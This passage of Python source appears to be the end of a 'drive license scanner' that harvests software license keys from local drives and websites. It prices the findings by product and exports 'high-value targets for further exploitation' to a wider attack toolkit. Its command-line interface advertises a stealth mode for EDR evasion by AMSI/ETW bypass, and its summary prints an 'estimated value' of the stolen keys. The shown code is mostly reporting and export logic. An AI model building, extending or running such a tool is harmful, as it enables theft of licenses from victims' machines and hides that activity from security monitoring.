        
        # Group by application
        for finding in findings:
            app = summary['by_application'].setdefault(finding.application, {'count': 0, 'types': {}})
            app['count'] += 1
            app['types'][finding.content_type] = app['types'].get(finding.content_type, 0) + 1
        
        # Group by content type
        for finding in findings:
            ctype = summary['by_type'].setdefault(finding.content_type, 0)
            summary['by_type'][finding.content_type] += 1
        
        # High-value findings (licenses with keys or expiry dates)
        high_value = [f for f in findings if f.license_key or f.expiry_date]
        summary['high_value'] = len(high_value)
        
        # Estimate potential revenue (rough valuation)
        value_map = {
            'Adobe': 500, 'Microsoft Office': 300, 'Autodesk': 1000,
            'JetBrains': 200, 'VMware': 800, 'Corel': 150
        }
        for finding in high_value:
            app_value = value_map.get(finding.application, 100)
            summary['potential_revenue'] += app_value
        
        # License type distribution
        for finding in findings:
            ltype = 'Active' if not finding.expiry_date else (
                'Expired' if self._is_expired(finding.expiry_date) else 'Valid'
            )
            summary['license_types'][ltype] = summary['license_types'].get(ltype, 0) + 1
        
        return summary
    
    def _is_expired(self, expiry_date: str) -> bool:
        """Check if license is expired"""
        try:
            # Parse various date formats
            for fmt in ['%Y-%m-%d', '%m/%d/%Y', '%d/%m/%Y']:
                try:
                    exp_date = datetime.strptime(expiry_date, fmt)
                    return exp_date < datetime.now()
                except ValueError:
                    continue
        except:
            pass
        return False
    
    def save_detailed_report(self, findings: List[LicenseFinding], scan_time: float) -> Path:
        """Save comprehensive license report"""
        report_dir = self.db_path.parent
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        report_path = report_dir / f"license_scan_{timestamp}.json"
        
        # Convert findings to serializable format
        serializable_findings = []
        for finding in findings:
            serializable = asdict(finding)
            serializable['timestamp'] = finding.timestamp  # Already ISO format
            serializable_findings.append(serializable)
        
        report_data = {
            'scan_timestamp': datetime.now().isoformat(),
            'scan_duration': scan_time,
            'drives_scanned': self.drives,
            'total_findings': len(findings),
            'findings': serializable_findings,
            'summary': self.generate_summary_report(findings, scan_time)
        }
        
        try:
            with open(report_path, 'w', encoding='utf-8') as f:
                json.dump(report_data, f, indent=2, ensure_ascii=False)
            
            # Also save CSV for easy import
            csv_path = report_path.with_suffix('.csv')
            if serializable_findings:
                import csv
                with open(csv_path, 'w', newline='', encoding='utf-8') as f:
                    writer = csv.DictWriter(f, fieldnames=serializable_findings[0].keys())
                    writer.writeheader()
                    writer.writerows(serializable_findings)
            
            print(f"{Fore.GREEN}[+] Detailed report saved: {report_path}{Style.RESET_ALL}")
            if csv_path.exists():
                print(f"{Fore.GREEN}[+] CSV export: {csv_path}{Style.RESET_ALL}")
            
            return report_path
            
        except Exception as e:
            print(f"{Fore.RED}[!] Report save failed: {e}{Style.RESET_ALL}")
            return None
    
    async def export_to_toolkit(self, findings: List[LicenseFinding]) -> Dict:
        """Export findings in format compatible with unified_toolkit.py"""
        toolkit_data = {
            'license_keys': [],
            'activation_info': [],
            'software_inventory': [],
            'high_value_targets': []
        }
        
        for finding in findings:
            if finding.license_key:
                toolkit_data['license_keys'].append({
                    'key': finding.license_key,
                    'application': finding.application,
                    'source': finding.path,
                    'type': finding.content_type,
                    'drive': finding.drive
                })
            
            if finding.content_type in ['installed_program', 'wmi_program']:
                toolkit_data['software_inventory'].append({
                    'name': finding.application,
                    'version': finding.version,
                    'source': finding.path,
                    'install_type': finding.content_type
                })
            
            # High-value targets for further exploitation
            if finding.application in ['Adobe', 'Microsoft Office', 'Autodesk', 'VMware']:
                toolkit_data['high_value_targets'].append({
                    'application': finding.application,
                    'path': finding.path,
                    'type': finding.content_type,
                    'key_present': bool(finding.license_key),
                    'expiry': finding.expiry_date
                })
        
        return toolkit_data

# ===================================================================
# CLI INTERFACE & UNIFIED TOOLKIT INTEGRATION
# ===================================================================

def main():
    """Command line interface for drive license scanner"""
    import argparse
    
    parser = argparse.ArgumentParser(
        description="Production Drive License Scanner - Harvest licenses from C: and D: drives",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python drive_license_scanner.py              # Scan C: and D: drives
  python drive_license_scanner.py --drives C:  # Scan only C: drive
  python drive_license_scanner.py --stealth    # Enable EDR evasion
  python drive_license_scanner.py --ai         # Enable AI analysis
  python drive_license_scanner.py --export     # Export to toolkit format
        """
    )
    
    parser.add_argument('--drives', nargs='+', default=['C:', 'D:'],
                       help='Drives to scan (default: C: D:)')
    parser.add_argument('--stealth', action='store_true',
                       help='Enable EDR evasion (AMSI/ETW bypass)')
    parser.add_argument('--ai', action='store_true',
                       help='Enable AI analysis of findings')
    parser.add_argument('--db', default='pull_reports/license_harvest.db',
                       help='Database path for findings')
    parser.add_argument('--export', action='store_true',
                       help='Export findings in toolkit format')
    parser.add_argument('--max-depth', type=int, default=4,
                       help='Maximum directory recursion depth for file scan (default: 4)')
    parser.add_argument('--web-scan', help="URL to start a web scan for licenses.")
    parser.add_argument('--web-depth', type=int, default=2, help="Crawling depth for web scan.")
    parser.add_argument('--verbose', '-v', action='store_true',
                       help='Verbose output with progress indicators')
    
    args = parser.parse_args()
    
    # Initialize scanner
    scanner = DriveLicenseScanner(
        drives=args.drives,
        stealth=args.stealth,
        db_path=args.db,
        ai_analysis=args.ai
    )
    
    # Run scan
    print(f"{Fore.MAGENTA}[DRIVE LICENSE SCANNER v1.0]{Style.RESET_ALL}")
    print(f"Scanning drives: {', '.join(args.drives)}")

    if args.stealth:
        print(f"{Fore.GREEN}[STEALTH] EDR evasion enabled{Style.RESET_ALL}")
    if args.ai:
        print(f"{Fore.GREEN}[AI] Analysis enabled{Style.RESET_ALL}")
    
    if args.web_scan:
        asyncio.run(scanner.scan_web(args.web_scan, depth=args.web_depth))
        return

    # Execute full scan
    results = asyncio.run(scanner.run_full_scan())
    
    # Export if requested
    if args.export:
        toolkit_export = scanner.export_to_toolkit(results['findings'])
        export_path = Path(args.db).parent / f"toolkit_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(export_path, 'w') as f:
            json.dump(toolkit_export, f, indent=2)
        print(f"{Fore.GREEN}[+] Toolkit export: {export_path}{Style.RESET_ALL}")
    
    # Show summary
    summary = results['summary']
    print(f"\n{Fore.GREEN}[EXECUTIVE SUMMARY]{Style.RESET_ALL}")
    print(f"📊 Total Findings: {summary['total_findings']}")
    print(f"💰 Estimated Value: ${summary['potential_revenue']:,}")
    print(f"🎯 High-Value Targets: {summary['high_value']}")
    
    if summary['by_application']:
        print(f"\n{Fore.CYAN}[TOP APPLICATIONS]{Style.RESET_ALL}")
        for app, data in sorted(summary['by_application'].items(), key=lambda x: x[1]['count'], reverse=True)[:10]:
            print(f"  {data['count']:2d} × {app:<20} ({data['types'].get('license_file', 0)} license files)")
    
    return results

# Unified toolkit integration
async def scan_drive_licenses(drives: List[str] = None, stealth: bool = True, 
                             ai_analysis: bool = True) -> Dict:
    """Integration function for unified_toolkit.py"""
    scanner = DriveLicenseScanner(drives=drives, stealth=stealth, ai_analysis=ai_analysis)
    return await scanner.run_full_scan()

if __name__ == "__main__":
    results = main()
    sys.exit(0 if results['summary']['total_findings'] > 0 else 1)
